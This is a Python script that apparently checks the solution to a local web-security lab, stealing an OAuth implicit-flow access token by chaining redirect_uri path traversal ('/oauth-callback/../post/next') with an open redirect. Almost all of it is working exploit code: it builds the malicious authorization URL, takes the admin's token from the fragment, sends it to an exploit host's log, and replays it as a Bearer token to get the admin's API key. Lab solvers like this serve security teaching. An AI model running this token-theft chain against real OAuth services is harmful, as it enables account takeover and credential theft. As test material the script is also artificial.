#!/usr/bin/env python3
"""
Verify: Stealing OAuth access tokens via an open redirect.

Mirrors the official solution:
  1. Log in via social media (wiener) — implicit flow; the token arrives in
     the URL FRAGMENT of /oauth-callback (invisible to servers).
  2. Test /auth with an EXTERNAL redirect_uri → blocked (whitelist). With
     /oauth-callback/../post?postId=1 → allowed (no path normalization).
  3. The blog's /post/next?path=... is an OPEN REDIRECT (absolute URLs OK).
  4. Chain: /auth?redirect_uri=<blog>/oauth-callback/../post/next?path=
     <exploit>/exploit&response_type=token → the victim's browser carries the
     token (fragment) to the exploit script, which logs it as a query param.
  5. GET /me with the stolen Bearer token → the admin's API key → submit.
"""
import http.cookiejar
import json
import re
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:4400"
BLOG = "blog.lvh.me:4400"
SOCIAL = "social.lvh.me:4400"
EXPLOIT = "exploit.lvh.me:4400"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class Browser:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar), _NoRedirect())

    def _send(self, host, path, data=None, headers=None):
        req = urllib.request.Request(f"{BASE}{path}", data=data)
        req.add_header("Host", host)
        for k, v in (headers or {}).items():
            req.add_header(k, v)
        try:
            resp = self.opener.open(req, timeout=8)
            return resp.status, resp.headers.get("Location"), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, (e.headers.get("Location") if e.headers else None), \
                e.read().decode("utf-8", "replace")

    def follow(self, host, path, data=None):
        cur_host, cur_path = host, path
        for _ in range(10):
            st, loc, body = self._send(cur_host, cur_path, data)
            data = None
            if st not in (301, 302, 303) or not loc:
                return st, cur_host, cur_path, body
            parsed = urllib.parse.urlparse(loc)
            if parsed.netloc:
                cur_host = parsed.netloc
                cur_path = urllib.parse.urlunparse(("", "", parsed.path, "",
                                                   parsed.query, ""))
            else:
                cur_path = loc
        return st, cur_host, cur_path, body

    def get(self, host, path, headers=None):
        # headers only apply to the first hop here
        st, loc, body = self._send(host, path, headers=headers)
        if st in (301, 302, 303) and loc:
            parsed = urllib.parse.urlparse(loc)
            return self.follow(parsed.netloc, urllib.parse.urlunparse(
                ("", "", parsed.path, "", parsed.query, "")))
        return st, host, path, body

    def post(self, host, path, fields):
        return self.follow(host, path, urllib.parse.urlencode(fields).encode())


def fragment_of(location):
    return urllib.parse.urlparse(location).fragment


def main():
    attacker = Browser()

    # 1) normal social login (wiener) — implicit flow, token in fragment
    attacker.post(SOCIAL, "/social-login-do", {"username": "wiener", "password": "peter"})
    st, loc, body = attacker._send(SOCIAL,
        "/auth?" + urllib.parse.urlencode({
            "client_id": "lab-blog-client",
            "redirect_uri": f"http://{BLOG}/oauth-callback",
            "response_type": "token",
            "scope": "openid profile email", "nonce": "1"}))
    frag = fragment_of(loc or "")
    print(f"[1] /auth (implicit) -> {st}; fragment: {frag[:50]}... "
          f"(token issued = 'access_token=' in frag)")

    # 2) redirect_uri validation: external BLOCKED, /../ ALLOWED
    st_ext, _, _ = attacker._send(SOCIAL,
        "/auth?" + urllib.parse.urlencode({
            "client_id": "lab-blog-client",
            "redirect_uri": f"http://{EXPLOIT}/exploit",
            "response_type": "token", "scope": "openid profile email"}))
    print(f"[2a] external redirect_uri -> {st_ext} (blocked = {st_ext == 400})")
    st_trav, loc_trav, _ = attacker._send(SOCIAL,
        "/auth?" + urllib.parse.urlencode({
            "client_id": "lab-blog-client",
            "redirect_uri": f"http://{BLOG}/oauth-callback/../post?postId=1",
            "response_type": "token", "scope": "openid profile email"}))
    print(f"[2b] /oauth-callback/../post?postId=1 -> {st_trav} "
          f"(traversal accepted = {st_trav == 302})")

    # 3) open redirect on the blog
    st_or, loc_or, _ = attacker._send(BLOG, "/post/next?path=http://example.com/x")
    print(f"[3] /post/next?path=... -> {st_or}; Location: {loc_or} "
          f"(open redirect = {loc_or == 'http://example.com/x'})")

    # 4) the CHAIN against the victim (admin social session)
    victim = Browser()
    victim.post(SOCIAL, "/social-login-do", {"username": "admin", "password": "adminpass"})
    chain = urllib.parse.urlencode({
        "client_id": "lab-blog-client",
        "redirect_uri": (f"http://{BLOG}/oauth-callback/../post/next"
                         f"?path=http://{EXPLOIT}/exploit"),
        "response_type": "token",
        "scope": "openid profile email", "nonce": "399721827"})
    st, loc, body = victim._send(SOCIAL, f"/auth?{chain}")
    print(f"[4] chain /auth -> {st}; Location: {(loc or '')[:90]}...")
    frag = fragment_of(loc or "")
    token = re.search(r"access_token=([0-9a-f]+)", frag)
    stolen = token.group(1) if token else None
    print(f"    victim token in fragment = {stolen}")
    # (browser would follow: blog /post/next → exploit /exploit#token...;
    #  the exploit script converts the fragment into ?access_token=... → log)
    victim.get(EXPLOIT, f"/?access_token={stolen}")
    st, h, p, log = attacker.get(EXPLOIT, "/log")
    print(f"    exploit log captured: {'access_token=' in log}")

    # 5) use the stolen token → admin's API key → submit
    st, h, p, body = attacker.get(SOCIAL, "/me",
                                   headers={"Authorization": f"Bearer {stolen}"})
    data = json.loads(body)
    apikey = data.get("apikey")
    print(f"[5] GET /me (Bearer stolen) -> {st}; apikey = {apikey}")
    st, h, p, body = attacker.post(BLOG, "/submit-solution", {"answer": apikey})
    solved = "Congratulations" in body
    print(f"[6] submit apikey -> {st}: solved = {solved}")

    print("\nRESULT:", "SOLVED" if (stolen and apikey and solved) else "RETRY")


if __name__ == "__main__":
    main()